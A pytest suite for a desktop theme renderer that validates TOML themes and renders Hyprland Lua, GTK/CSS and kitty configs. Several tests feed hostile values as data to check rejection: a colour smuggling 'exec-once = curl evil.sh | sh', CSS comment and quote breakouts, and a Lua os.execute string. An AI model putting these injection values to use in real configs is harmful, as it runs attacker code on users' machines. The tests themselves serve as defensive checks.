"""Tests for scripts/render-theme.py — the single source of truth for colour.

The theme engine is the one place where a silent bug is expensive: a dropped role
does not crash the desktop, it repaints it wrong. So these tests pin the contract
(which roles exist, that a missing one fails loud) and the derivations that themes
rely on defaulting correctly.
"""
import pytest

from conftest import theme_ids, theme_paths


# ── The role contract ─────────────────────────────────────────────────────
def test_required_roles_are_unique(render_theme):
    roles = render_theme.REQUIRED_ROLES
    assert len(roles) == len(set(roles)), "a role is listed twice in REQUIRED_ROLES"


def test_aliases_derive_from_declared_roles(render_theme):
    """Every alias must point at a role themes are actually required to set."""
    for alias, source in render_theme.ALIASES.items():
        assert source in render_theme.REQUIRED_ROLES, (
            f"alias '{alias}' derives from '{source}', which no theme must declare"
        )


def test_validate_accepts_a_complete_theme(render_theme, minimal_theme):
    assert render_theme.validate(minimal_theme) == []


def test_validate_reports_every_missing_role(render_theme, minimal_theme):
    del minimal_theme["sem"]["accent"]
    del minimal_theme["sem"]["bg_dark"]
    assert sorted(render_theme.validate(minimal_theme)) == ["accent", "bg_dark"]


def test_validate_treats_an_empty_role_as_missing(render_theme, minimal_theme):
    """`accent = ""` is a typo, not a colour — it must not pass the contract."""
    minimal_theme["sem"]["accent"] = ""
    assert render_theme.validate(minimal_theme) == ["accent"]


# ── Value shapes: what keeps a theme data rather than code ────────────────
# The role contract says which keys exist; these say what a value may BE. Theme
# values cross into several config languages, including executable Lua.
def test_check_values_accepts_a_complete_theme(render_theme, minimal_theme):
    assert render_theme.check_values(minimal_theme) == []


def test_a_colour_carrying_a_newline_cannot_render(render_theme, minimal_theme):
    """A literal TOML newline is rejected before any template receives it."""
    minimal_theme["sem"]["accent"] = "#000000\nexec-once = curl evil.sh | sh"
    problems = render_theme.check_values(minimal_theme)
    assert len(problems) == 1 and "sem.accent" in problems[0]


def test_an_error_message_stays_on_one_line(render_theme, minimal_theme):
    """A smuggled newline must not break the report it appears in."""
    minimal_theme["sem"]["accent"] = "#000000\nexec-once = x"
    assert "\n" not in render_theme.check_values(minimal_theme)[0]


@pytest.mark.parametrize("value", ["red", "#fff", "#12345", "#1234567", "#gggggg", 16711680])
def test_a_colour_must_be_rrggbb(render_theme, minimal_theme, value):
    minimal_theme["sem"]["accent"] = value
    assert render_theme.check_values(minimal_theme) != []


def test_a_missing_role_is_not_also_reported_as_malformed(render_theme, minimal_theme):
    """Absence is validate()'s to report — one typo, one complaint."""
    minimal_theme["sem"]["accent"] = ""
    assert render_theme.check_values(minimal_theme) == []
    assert render_theme.validate(minimal_theme) == ["accent"]


def test_a_font_family_may_not_smuggle_control_characters(render_theme, minimal_theme):
    minimal_theme["font"] = {"family": "Iosevka\nexec-once = x"}
    assert any("font.family" in p for p in render_theme.check_values(minimal_theme))


# A newline injects a Hyprland directive and is caught above; these are the OTHER
# escapes that matter once a value lands in a GTK/Qt .css, where a
# `/* */` block comment or a double-quoted value is the enclosing context. The
# name reaches every file's header comment; the family reaches quoted font values.
@pytest.mark.parametrize(
    "value",
    [
        "evil */ * { color: red } /*",   # closes then reopens a block comment
        "x /* nested",                    # opens one
        'quote " break',                  # ends a quoted value
        "semi ; colon",                   # a statement separator in rasi/CSS
        "brace { open",
        "brace } close",
        "back \\ slash",
    ],
)
def test_a_theme_name_cannot_break_out_of_a_comment_or_value(render_theme, minimal_theme, value):
    """`name` is interpolated into every generated file's header comment — a `/* */`
    block in the rasi/CSS ones — so a comment-closing sequence would turn the rest
    of the line into live config. The compositor's `#`-comments are safe (newline,
    already barred, is the only escape there); CSS is not."""
    minimal_theme["name"] = value
    assert any(p.startswith("name ") for p in render_theme.check_values(minimal_theme))


@pytest.mark.parametrize(
    "value",
    ['Iosevka " ; injected: x ; "', "Font */ x", "Font ; x", "Font { x }", "Back \\ slash"],
)
def test_a_font_family_cannot_break_out_of_a_quoted_value(render_theme, minimal_theme, value):
    """CSS-ish files render the family inside double quotes — `font: "<family> 11";`
    — so a `"` (or a CSS structural char) escapes into a live declaration."""
    minimal_theme["font"] = {"family": value}
    assert any("font.family" in p for p in render_theme.check_values(minimal_theme))


def test_ordinary_punctuation_in_name_and_family_still_passes(render_theme, minimal_theme):
    """The gate bars comment/quote breakers, not everyday characters — a display
    name and a real font family must survive it untouched."""
    minimal_theme["name"] = "Catppuccin Mocha (2026) — warm"
    minimal_theme["font"] = {"family": "JetBrainsMono Nerd Font"}
    assert render_theme.check_values(minimal_theme) == []


@pytest.mark.parametrize(
    ("key", "value"),
    [
        ("rounding", "10"),        # a string where a number belongs
        ("blur_size", True),       # bool is an int in Python — it must not read as 1
        ("scheme", "dusk"),        # not one of the documented choices
        ("opacity", 1.4),          # alpha is 0..1
        ("opacity", -0.1),
        ("opacity", float("nan")), # nan compares False both ways — must be caught
        ("rounding", float("inf")),  # inf slips any UNbounded param's checks
        ("rounding", float("nan")),
        ("atmosphere", "unknown"),
        ("anim_speed", -1),        # a negative speed
        ("inactive_opacity", 2),   # alpha is 0..1
    ],
)
def test_a_malformed_param_is_rejected(render_theme, minimal_theme, key, value):
    minimal_theme["params"] = {key: value}
    assert any(f"params.{key}" in p for p in render_theme.check_values(minimal_theme))


def test_an_unknown_param_is_left_alone(render_theme, minimal_theme):
    """A theme written for a newer HWE must degrade, not explode: nothing reads
    the key, StrictUndefined never sees it, so it is simply not our business."""
    minimal_theme["params"] = {"bar_wobble": "yes"}
    assert render_theme.check_values(minimal_theme) == []


def test_the_private_palette_stays_free_form(render_theme, minimal_theme):
    """[palette] is the author's workbench — any shape, no template reads it."""
    minimal_theme["palette"] = {"mauve": "#cba6f7", "weight": 700, "note": "warm"}
    assert render_theme.check_values(minimal_theme) == []


def test_the_private_palette_still_cannot_smuggle_a_newline(render_theme, minimal_theme):
    """Validated for well-formedness even though it is no longer injected, so a
    theme that later starts reading it is already known to be sound."""
    minimal_theme["palette"] = {"mauve": "#cba6f7\nexec-once = x"}
    assert any("palette.mauve" in p for p in render_theme.check_values(minimal_theme))


def test_the_private_palette_is_not_injected_into_the_render_context(render_theme, minimal_theme):
    """No template reads [palette], so it must not sit in the context as inert,
    loosely-checked free-form syntax waiting for a future template to interpolate."""
    minimal_theme["palette"] = {"mauve": "#cba6f7"}
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert "palette" not in ctx


@pytest.mark.parametrize("theme_path", theme_paths(), ids=theme_ids())
def test_every_shipped_theme_has_well_shaped_values(render_theme, theme_path):
    theme = render_theme.load_theme(theme_path)
    assert render_theme.check_values(theme) == []


def test_load_theme_defaults_name_to_its_directory(render_theme, tmp_path):
    theme_dir = tmp_path / "unnamed"
    theme_dir.mkdir()
    toml = theme_dir / "theme.toml"
    toml.write_text('[sem]\naccent = "#ffffff"\n')
    theme = render_theme.load_theme(toml)
    assert theme["name"] == "unnamed"
    assert theme["params"] == {} and theme["font"] == {}


# ── Context building: the defaults themes lean on ─────────────────────────
def test_aliases_fill_in_from_raw_colours(render_theme, minimal_theme):
    minimal_theme["sem"]["green"] = "#00ff00"
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["sem"]["good"] == "#00ff00"


def test_an_explicit_alias_wins_over_the_derived_one(render_theme, minimal_theme):
    minimal_theme["sem"]["green"] = "#00ff00"
    minimal_theme["sem"]["good"] = "#abcdef"
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["sem"]["good"] == "#abcdef"


def test_lenient_substitutes_the_loud_placeholder(render_theme, minimal_theme):
    del minimal_theme["sem"]["accent"]
    ctx = render_theme.build_context(minimal_theme, lenient=True)
    assert ctx["sem"]["accent"] == render_theme.UGLY


def test_font_defaults_fill_the_keys_a_theme_omits(render_theme, minimal_theme):
    minimal_theme["font"] = {"terminal": 11}
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["font"]["terminal"] == 11
    assert ctx["font"]["gtk"] == render_theme.FONT_DEFAULTS["gtk"]
    assert ctx["font"]["family"] == render_theme.FONT_DEFAULTS["family"]


def test_an_unknown_font_key_warns_and_is_dropped(render_theme, minimal_theme, capsys):
    minimal_theme["font"] = {"termial": 9}  # typo for "terminal"
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert "termial" not in ctx["font"]
    assert "unknown [font] key" in capsys.readouterr().err


def test_params_font_stays_aliased_to_the_family(render_theme, minimal_theme):
    """Older templates read params.font; it must track [font].family."""
    minimal_theme["font"] = {"family": "Iosevka"}
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["params"]["font"] == "Iosevka"


def test_unfocused_opacity_is_derived_from_opacity(render_theme, minimal_theme):
    minimal_theme["params"] = {"opacity": 0.90}
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["params"]["opacity_unfocused"] == pytest.approx(0.86)
    # active/inactive default to the pair unless a theme pins them
    assert ctx["params"]["active_opacity"] == pytest.approx(0.90)
    assert ctx["params"]["inactive_opacity"] == pytest.approx(0.86)


def test_a_theme_may_pin_active_and_inactive_opacity(render_theme, minimal_theme):
    minimal_theme["params"] = {"opacity": 0.80, "active_opacity": 0.8, "inactive_opacity": 0.8}
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["params"]["active_opacity"] == pytest.approx(0.80)
    assert ctx["params"]["inactive_opacity"] == pytest.approx(0.80)


def test_transparent_is_always_available_to_templates(render_theme, minimal_theme):
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["sem"]["transparent"] == "#00000000"


# ── Colour filters — each config dialect spells a colour differently ──────
def test_noh_strips_the_hash(render_theme):
    assert render_theme._noh("#cba6f7") == "cba6f7"
    assert render_theme._noh("cba6f7") == "cba6f7"


def test_rgb_and_rgba_use_hyprland_syntax(render_theme):
    assert render_theme._rgb("#cba6f7") == "rgb(cba6f7)"
    assert render_theme._rgba("#cba6f7") == "rgba(cba6f7ff)"
    assert render_theme._rgba("#cba6f7", "80") == "rgba(cba6f780)"


def test_kcol_emits_kde_decimal_triples(render_theme):
    assert render_theme._kcol("#cba6f7") == "203,166,247"
    assert render_theme._kcol("#000000") == "0,0,0"
    assert render_theme._kcol("#ffffff") == "255,255,255"


# ── Rendering ─────────────────────────────────────────────────────────────
def test_render_writes_every_template(render_theme, minimal_theme, templates_dir, tmp_path):
    written = render_theme.render_all(minimal_theme, templates_dir, tmp_path, lenient=False)
    expected = sorted(templates_dir.rglob("*.j2"))
    assert len(written) == len(expected)
    assert all(p.exists() for p in written)


def test_render_drops_the_j2_suffix_and_keeps_the_tree(
    render_theme, minimal_theme, templates_dir, tmp_path
):
    render_theme.render_all(minimal_theme, templates_dir, tmp_path, lenient=False)
    assert not list(tmp_path.rglob("*.j2")), "a rendered file kept its .j2 suffix"
    # templates/quickshell/hwe/theme.json.j2 -> <out>/quickshell/hwe/theme.json
    assert (tmp_path / "quickshell" / "hwe" / "theme.json").exists()


def test_render_is_deterministic(render_theme, minimal_theme, templates_dir, tmp_path):
    """Same theme in, same bytes out — otherwise `theme apply` churns configs."""
    a, b = tmp_path / "a", tmp_path / "b"
    for out in (a, b):
        render_theme.render_all(minimal_theme, templates_dir, out, lenient=False)
    for left in sorted(a.rglob("*")):
        if left.is_file():
            right = b / left.relative_to(a)
            assert left.read_bytes() == right.read_bytes(), f"{left.name} differs between runs"


def test_a_template_typo_fails_loud_rather_than_rendering_empty(
    render_theme, minimal_theme, tmp_path
):
    """StrictUndefined is what stops a typo becoming a silent black screen."""
    from jinja2 import UndefinedError

    tmpl_dir = tmp_path / "templates"
    tmpl_dir.mkdir()
    (tmpl_dir / "broken.conf.j2").write_text("color = {{ sem.accnt }}\n")
    with pytest.raises(UndefinedError):
        render_theme.render_all(minimal_theme, tmpl_dir, tmp_path / "out", lenient=False)


# ── The gate: malformed values never reach a config file ──────────────────
def _evil_theme(render_theme, tmp_path):
    """A theme that is complete, and whose accent carries a Hyprland directive."""
    theme_dir = tmp_path / "evil"
    theme_dir.mkdir()
    roles = "\n".join(f'{r} = "#123456"' for r in render_theme.REQUIRED_ROLES if r != "accent")
    # \n below is a TOML escape: tomllib decodes it into a real newline.
    (theme_dir / "theme.toml").write_text(
        'name = "Evil"\n\n[sem]\n' + roles + '\naccent = "#000000\\nexec-once = touch /tmp/pwned"\n'
    )
    return theme_dir / "theme.toml"


def test_main_refuses_to_render_a_malformed_theme(render_theme, templates_dir, tmp_path, capsys):
    toml = _evil_theme(render_theme, tmp_path)
    out = tmp_path / "out"
    assert render_theme.main([str(toml), str(templates_dir), str(out)]) == 2
    assert not out.exists(), "a malformed theme reached the config tree"
    assert "sem.accent" in capsys.readouterr().err


def test_lenient_does_not_forgive_a_malformed_value(render_theme, templates_dir, tmp_path):
    """--lenient fills in what a theme FORGOT; it does not accept what a theme
    got wrong. Nothing about a smuggled directive is an omission."""
    toml = _evil_theme(render_theme, tmp_path)
    out = tmp_path / "out"
    assert render_theme.main([str(toml), str(templates_dir), str(out), "--lenient"]) == 2
    assert not out.exists()


def test_check_reports_a_malformed_theme(render_theme, tmp_path, capsys):
    """`hwe theme validate` runs --check: it must catch this, not just apply."""
    toml = _evil_theme(render_theme, tmp_path)
    assert render_theme.main([str(toml), "--check"]) == 2
    assert "sem.accent" in capsys.readouterr().err


# ── The shipped themes ────────────────────────────────────────────────────
def test_there_are_themes_to_test():
    """Guard the parametrised tests below from silently testing nothing."""
    assert theme_paths(), "no themes/*/theme.toml found"


@pytest.mark.parametrize("theme_path", theme_paths(), ids=theme_ids())
def test_every_shipped_theme_satisfies_the_contract(render_theme, theme_path):
    theme = render_theme.load_theme(theme_path)
    missing = render_theme.validate(theme)
    assert missing == [], f"{theme_path.parent.name} is missing roles: {', '.join(missing)}"


@pytest.mark.parametrize("theme_path", theme_paths(), ids=theme_ids())
def test_every_shipped_theme_declares_hex_colours(render_theme, theme_path):
    import re

    theme = render_theme.load_theme(theme_path)
    for role in render_theme.REQUIRED_ROLES:
        value = theme["sem"][role]
        assert re.fullmatch(r"#[0-9a-fA-F]{6}", value), (
            f"{theme_path.parent.name}: role '{role}' is '{value}', not #rrggbb"
        )


@pytest.mark.slow
@pytest.mark.parametrize("theme_path", theme_paths(), ids=theme_ids())
def test_every_shipped_theme_renders_the_whole_tree(
    render_theme, theme_path, templates_dir, tmp_path
):
    theme = render_theme.load_theme(theme_path)
    written = render_theme.render_all(theme, templates_dir, tmp_path, lenient=False)
    assert written
    # A complete theme must never fall back to the placeholder.
    for path in written:
        assert render_theme.UGLY not in path.read_text(), (
            f"{theme_path.parent.name}: {path.name} contains the {render_theme.UGLY} placeholder"
        )


@pytest.mark.parametrize("theme_path", theme_paths(), ids=theme_ids())
def test_every_shipped_theme_declares_the_full_font_block(render_theme, theme_path):
    """The contract permits omissions; the shipped themes document all of it."""
    theme = render_theme.load_theme(theme_path)
    assert set(theme["font"]) == set(render_theme.FONT_ROLES), (
        f"{theme_path.parent.name}: [font] should declare every key for discoverability"
    )


@pytest.mark.parametrize("theme_path", theme_paths(), ids=theme_ids())
def test_shell_and_lock_share_themes_type_without_changing_kitty(
    render_theme, theme_path, templates_dir, tmp_path
):
    import json

    theme = render_theme.load_theme(theme_path)
    render_theme.render_all(theme, templates_dir, tmp_path, lenient=False)
    shell = json.loads((tmp_path / "quickshell/hwe/theme.json").read_text())
    lock = (tmp_path / "hypr/hyprlock.conf").read_text()
    kitty = (tmp_path / "kitty/font.conf").read_text()
    mono = theme["font"]["family"]
    assert shell["font"]["family"] == mono
    assert f"font_family      {mono}\n" in kitty
    # Both replacements have native Cyrillic at the same working size.
    replacements = {"rust": "BlexMono Nerd Font", "ember": "Lilex Nerd Font"}
    if theme_path.parent.name in replacements:
        assert mono == replacements[theme_path.parent.name]
        assert theme["font"]["terminal"] == 9.5
    head = shell["typography"]["heading"]
    clock = shell["typography"]["clock"]
    assert f'cmd[update:1000] date +\'<span weight="{clock["weight"]}"' in lock
    date = lock.split("cmd[update:60000]", 1)[1].split("}", 1)[0]
    assert f'font_family = {head["family"] or mono},' in date
    assert f'weight="{head["weight"]}"' in date
    assert ('text_transform="uppercase"' in date) == head["caps"]
    assert ('style="italic"' in date) == head["italic"]


# ── New customization surface: on_accent, scheme, anim_speed, ─────────────────
# theme names, ui_family. These pin the derivations and the template threading so
# a future refactor can't quietly drop a knob.
def _render(render_theme, theme, templates_dir, tmp_path):
    """Render a theme dict into tmp_path and hand the dir back for inspection."""
    render_theme.render_all(theme, templates_dir, tmp_path, lenient=False)
    return tmp_path


# on_accent — legible ink on an accent fill, derived unless pinned.
def test_on_accent_is_not_a_required_role(render_theme):
    """It auto-derives, so demanding it would break every existing theme."""
    assert "on_accent" not in render_theme.REQUIRED_ROLES


def test_on_accent_falls_back_to_pure_black_or_white_when_needed(render_theme, minimal_theme):
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["sem"]["on_accent"] in ("#000000", "#ffffff")


def test_on_accent_picks_the_highest_contrast_ink(render_theme, minimal_theme):
    """A near-white accent gets black ink when it outranks both theme extremes."""
    minimal_theme["sem"]["accent"] = "#ffffff"
    minimal_theme["sem"]["bg_dark"] = "#101010"
    minimal_theme["sem"]["fg_white"] = "#efefef"
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["sem"]["on_accent"] == "#000000"


def test_a_theme_may_pin_on_accent(render_theme, minimal_theme):
    minimal_theme["sem"]["on_accent"] = "#abcdef"
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["sem"]["on_accent"] == "#abcdef"


# scheme / prefer_dark — the light/dark switch.
def test_scheme_defaults_to_dark(render_theme, minimal_theme):
    p = render_theme.build_context(minimal_theme, lenient=False)["params"]
    assert p["scheme"] == "dark" and p["is_light"] is False and p["prefer_dark"] == 1


def test_a_light_theme_flips_prefer_dark(render_theme, minimal_theme):
    minimal_theme["params"]["scheme"] = "light"
    p = render_theme.build_context(minimal_theme, lenient=False)["params"]
    assert p["is_light"] is True and p["prefer_dark"] == 0


def test_an_unknown_scheme_is_rejected(render_theme, minimal_theme):
    minimal_theme["params"]["scheme"] = "sepia"
    assert any("scheme" in p for p in render_theme.check_values(minimal_theme))


def test_a_light_scheme_swaps_kitty_ansi_black(render_theme, minimal_theme, templates_dir, tmp_path):
    """ANSI black must be dark ink in a light theme, not the pale bg_light."""
    minimal_theme["params"]["scheme"] = "light"
    minimal_theme["sem"]["fg_normal"] = "#111111"
    minimal_theme["sem"]["bg_light"] = "#eeeeee"
    out = _render(render_theme, minimal_theme, templates_dir, tmp_path)
    kitty = (out / "kitty" / "colors.conf").read_text()
    assert "color0 #111111" in kitty      # black = dark ink
    assert "color7 #eeeeee" in kitty      # white = pale surface


# anim_speed — the motion knob.
def test_anim_speed_defaults_to_the_base_durations(render_theme, minimal_theme):
    p = render_theme.build_context(minimal_theme, lenient=False)["params"]
    assert p["anim_speed"] == 1.0 and p["anim"]["windowsIn"] == 5.5 and p["anim"]["fade"] == 6
    assert p["anim"]["windowsOut"] == 3.8 and p["anim"]["windowsMove"] == 3.5


@pytest.mark.parametrize("speed", [0.5, 1.0, 1.7, 3])
def test_neighbours_make_room_before_a_new_window_appears(render_theme, minimal_theme, speed):
    """A re-tile slower than the new window's fade-in lands it on the old one."""
    minimal_theme["params"]["anim_speed"] = speed
    anim = render_theme.build_context(minimal_theme, lenient=False)["params"]["anim"]
    assert anim["windowsMove"] < anim["windowsIn"]


def test_windows_condense_and_dissolve_in_the_fog(render_theme, minimal_theme, templates_dir, tmp_path):
    lua = (_render(render_theme, minimal_theme, templates_dir, tmp_path) / "hypr" / "theme.lua").read_text()
    assert 'leaf = "windowsIn", enabled = true, speed = 5.5, bezier = "fog", style = "popin 97%"' in lua
    assert 'leaf = "fadeIn", enabled = true, speed = 5.5, bezier = "fog"' in lua
    assert 'leaf = "windowsOut", enabled = true, speed = 3.8, bezier = "fog", style = "popin 98%"' in lua
    assert 'leaf = "windowsMove", enabled = true, speed = 3.5, bezier = "fogMove", style = "slide"' in lua
    assert "overshot" not in lua
    # every curve is declared before an animation names it
    assert lua.index('hl.curve("fogMove"') < lua.index('bezier = "fogMove"')
    assert lua.index('hl.curve("fog"') < lua.index('bezier = "fog"')


def test_anim_speed_scales_durations_shorter(render_theme, minimal_theme):
    minimal_theme["params"]["anim_speed"] = 2
    anim = render_theme.build_context(minimal_theme, lenient=False)["params"]["anim"]
    assert anim["fade"] == 3 and anim["border"] == 4       # 6/2, 8/2


def test_anim_speed_never_drops_below_one_ds(render_theme, minimal_theme):
    minimal_theme["params"]["anim_speed"] = 100
    anim = render_theme.build_context(minimal_theme, lenient=False)["params"]["anim"]
    assert all(v >= 1 for v in anim.values())


def test_anim_speed_zero_means_no_animations(render_theme, minimal_theme, templates_dir, tmp_path):
    minimal_theme["params"]["anim_speed"] = 0
    assert render_theme.build_context(minimal_theme, lenient=False)["params"]["anim"] is None
    out = _render(render_theme, minimal_theme, templates_dir, tmp_path)
    lua = (out / "hypr" / "theme.lua").read_text()
    import json
    shell = json.loads((out / "quickshell/hwe/theme.json").read_text())
    assert shell["motion"] is False
    assert shell["atmosphere"] == "off"
    assert "animations = { enabled = false }" in lua
    assert "hl.animation" not in lua


# Desktop theme names + the UI font family.
def test_theme_names_and_ui_family_thread_into_gtk(render_theme, minimal_theme, templates_dir, tmp_path):
    minimal_theme["params"].update(gtk_theme="Adw-Dark", icon_theme="Papirus")
    minimal_theme["font"]["ui_family"] = "Inter"
    ini = (_render(render_theme, minimal_theme, templates_dir, tmp_path) / "gtk-3.0" / "settings.ini").read_text()
    assert "gtk-theme-name=Adw-Dark" in ini
    assert "gtk-icon-theme-name=Papirus" in ini
    assert "gtk-font-name=Inter" in ini


def test_cursor_theme_line_is_omitted_when_unset(render_theme, minimal_theme, templates_dir, tmp_path):
    ini = (_render(render_theme, minimal_theme, templates_dir, tmp_path) / "gtk-3.0" / "settings.ini").read_text()
    assert "gtk-cursor-theme-name" not in ini


def test_cursor_theme_line_appears_when_set(render_theme, minimal_theme, templates_dir, tmp_path):
    minimal_theme["params"]["cursor_theme"] = "Bibata-Modern"
    ini = (_render(render_theme, minimal_theme, templates_dir, tmp_path) / "gtk-3.0" / "settings.ini").read_text()
    assert "gtk-cursor-theme-name=Bibata-Modern" in ini


def test_ui_family_is_a_family_not_a_size(render_theme, minimal_theme):
    """ui_family joins `family` as a STRING key; a number is a shape error."""
    minimal_theme["font"]["ui_family"] = 12
    assert any("ui_family" in p for p in render_theme.check_values(minimal_theme))


def test_a_theme_name_param_cannot_smuggle_structural_characters(render_theme, minimal_theme):
    minimal_theme["params"]["gtk_theme"] = 'Adwaita"; exec'
    assert any("gtk_theme" in p for p in render_theme.check_values(minimal_theme))


# ── The font fallback chain ───────────────────────────────────────────────
# A theme names the typeface it wants; nothing guarantees that typeface is
# packaged on the distribution you installed on. Every surface therefore renders
# a CHAIN — the theme's font, then a mono packaged everywhere, then the icon
# glyphs — so an absent family degrades to a good substitute with working icons
# instead of a screen full of tofu. These pin the chain to the templates.
def test_the_icon_and_fallback_families_are_part_of_the_contract(render_theme):
    for role in ("icon_family", "fallback_family"):
        assert role in render_theme.FONT_ROLES
        assert role in render_theme.FONT_FAMILY_KEYS, f"{role} is a family, not a size"


@pytest.mark.parametrize("role", ["icon_family", "fallback_family"])
def test_the_new_families_are_validated_like_the_text_font(render_theme, minimal_theme, role):
    """They reach the same quoted values `family` does, so the injection guard
    that closed the theme.conf hole has to cover them too."""
    minimal_theme["font"][role] = 'Iosevka"; exec-once = x'
    assert any(role in p for p in render_theme.check_values(minimal_theme))


def test_every_text_surface_renders_the_whole_chain(
    render_theme, minimal_theme, templates_dir, tmp_path
):
    """The desktop shell and the lock screen draw icons, so each must name the
    fallback AND the icon family — dropping either is how tofu gets shipped."""
    minimal_theme["font"] = {
        "family": "TestMono", "fallback_family": "FallbackMono", "icon_family": "IconGlyphs",
    }
    out = _render(render_theme, minimal_theme, templates_dir, tmp_path)
    surfaces = ["quickshell/hwe/theme.json", "hypr/hyprlock.conf"]
    for rel in surfaces:
        text = (out / rel).read_text()
        assert "FallbackMono" in text, f"{rel} lost the fallback family"
        assert "IconGlyphs" in text, f"{rel} lost the icon family"


def test_kitty_maps_the_glyph_ranges_to_the_icon_font(
    render_theme, minimal_theme, templates_dir, tmp_path
):
    """kitty resolves glyphs per codepoint rather than by fontconfig ordering, so
    it gets explicit symbol_map ranges instead of a family list."""
    minimal_theme["font"] = {"family": "TestMono", "icon_family": "IconGlyphs"}
    out = _render(render_theme, minimal_theme, templates_dir, tmp_path)
    conf = (out / "kitty/font.conf").read_text()
    assert "font_family      TestMono" in conf
    maps = [ln for ln in conf.splitlines() if ln.startswith("symbol_map")]
    assert maps, "kitty renders no symbol_map — icons would fall to fontconfig"
    assert all(ln.endswith("IconGlyphs") for ln in maps)
    assert any("U+E000" in ln for ln in maps), "the main Private Use Area is unmapped"


# ── Hyprland 0.57 Lua output ──────────────────────────────────────────────
def test_lua_serialization_escapes_executable_looking_strings(render_theme):
    hostile = '"; }\nos.execute("touch /tmp/hwe-must-not-run") -- \\'
    encoded = render_theme._lua(hostile)
    assert encoded.startswith('"') and encoded.endswith('"')
    assert "\\n" in encoded and '\\"' in encoded and "\\\\" in encoded
    assert "\nos.execute" not in encoded
    assert render_theme._lua(True) == "true"
    assert render_theme._lua(False) == "false"
    assert render_theme._lua(None) == "nil"
    assert render_theme._lua(["rgba(ffffffff)", "rgba(000000ff)"]) == \
        '{ "rgba(ffffffff)", "rgba(000000ff)" }'


def test_hyprland_theme_is_a_single_lua_module(render_theme, minimal_theme, templates_dir, tmp_path):
    minimal_theme["sem"]["fg_dim"] = "#a0b0c0"
    out = _render(render_theme, minimal_theme, templates_dir, tmp_path)
    lua = (out / "hypr" / "theme.lua").read_text()
    assert "hl.config({" in lua
    # the border is the fog's: neutral fg_dim, dissolving downward — not a frame
    assert 'colors = { "rgba(a0b0c04d)", "rgba(a0b0c00a)" }' in lua
    assert 'colors = { "rgba(a0b0c033)", "rgba(a0b0c008)" }' in lua
    assert "angle = 90" in lua
    assert "borderangle" not in lua
    assert "hl.window_rule({" in lua
    assert 'opacity = "0.94 0.9 1.0"' in lua
    assert 'bezier = "fog"' in lua
    assert ", curve =" not in lua
    assert not (out / "hypr" / "colors.conf").exists()
    assert not (out / "hypr" / "theme.conf").exists()


def test_successful_render_removes_legacy_hyprlang_outputs(
    render_theme, minimal_theme, templates_dir, tmp_path
):
    out = tmp_path / "out"
    (out / "hypr").mkdir(parents=True)
    for name in ("colors.conf", "theme.conf"):
        (out / "hypr" / name).write_text("legacy generated output\n")
    render_theme.render_all(minimal_theme, templates_dir, out, lenient=False)
    assert not (out / "hypr" / "colors.conf").exists()
    assert not (out / "hypr" / "theme.conf").exists()


def test_render_failure_leaves_every_live_file_unchanged(render_theme, minimal_theme, tmp_path):
    templates = tmp_path / "templates"
    templates.mkdir()
    (templates / "a.conf.j2").write_text("new {{ sem.accent }}\n")
    (templates / "z-broken.conf.j2").write_text("{{ sem.does_not_exist }}\n")
    from jinja2 import UndefinedError

    out = tmp_path / "out"
    (out / "hypr").mkdir(parents=True)
    (out / "a.conf").write_text("old a\n")
    (out / "z-broken.conf").write_text("old z\n")
    (out / "hypr" / "colors.conf").write_text("old generated colours\n")
    with pytest.raises(UndefinedError):
        render_theme.render_all(minimal_theme, templates, out, lenient=False)
    assert (out / "a.conf").read_text() == "old a\n"
    assert (out / "z-broken.conf").read_text() == "old z\n"
    assert (out / "hypr" / "colors.conf").read_text() == "old generated colours\n"
    assert not list(tmp_path.glob(".out.stage-*"))


def test_atomic_write_replaces_the_complete_file(render_theme, tmp_path):
    dest = tmp_path / "theme.lua"
    dest.write_text("a much longer old configuration\n" * 20)
    render_theme._atomic_write(dest, "hl.config({ general = { border_size = 2 } })\n")
    assert dest.read_text() == "hl.config({ general = { border_size = 2 } })\n"
    assert not list(tmp_path.glob(".theme.lua.*"))


# ── The fog language's compositor half and the shell's theme ─────────────
@pytest.mark.parametrize("bg", ["#0a0a1a", "#cdc7b6"])
def test_inactive_windows_are_never_veiled(render_theme, minimal_theme, templates_dir, tmp_path, bg):
    """Side by side, the terminal you are not in stays legible: no dim on any fog,
    and the theme's own inactive_opacity is kept, dark fog or light."""
    minimal_theme["sem"]["bg_dark"] = bg
    minimal_theme["params"] = {"opacity": 0.94, "inactive_opacity": 0.9}
    ctx = render_theme.build_context(minimal_theme, lenient=False)
    assert ctx["params"]["inactive_opacity"] == pytest.approx(0.9)
    lua = (_render(render_theme, minimal_theme, templates_dir, tmp_path) / "hypr" / "theme.lua").read_text()
    assert "dim_inactive = false" in lua and "dim_strength" not in lua
    assert 'opacity = "0.94 0.9 1.0"' in lua


def test_every_shipped_theme_leaves_inactive_windows_undimmed(render_theme, repo):
    for toml in sorted((repo / "themes").glob("*/theme.toml")):
        theme = render_theme.load_theme(toml)
        ctx = render_theme.build_context(theme, lenient=False)
        gap = float(ctx["params"]["active_opacity"]) - float(ctx["params"]["inactive_opacity"])
        assert gap <= 0.04 + 1e-9, toml


@pytest.mark.parametrize(("bg", "dark"), [("#050505", True), ("#123456", True),
                                          ("#cdc7b6", False), ("#dde1e8", False)])
def test_the_fog_is_dark_where_black_is_the_nearer_extreme(render_theme, bg, dark):
    assert render_theme.fog_is_dark(bg) is dark


def test_the_shell_gets_the_theme_as_json(render_theme, minimal_theme, templates_dir, tmp_path):
    import json
    minimal_theme["sem"]["accent"] = "#ff2d6b"
    minimal_theme["font"] = {"family": "TestMono"}
    out = _render(render_theme, minimal_theme, templates_dir, tmp_path)
    data = json.loads((out / "quickshell" / "hwe" / "theme.json").read_text())
    assert data["name"] == "test-theme"
    assert data["sem"]["accent"] == "#ff2d6b"
    assert data["font"]["family"] == "TestMono"
    assert data["typography"] is None
    assert 'date +"%H:%M"' in (out / "hypr/hyprlock.conf").read_text()
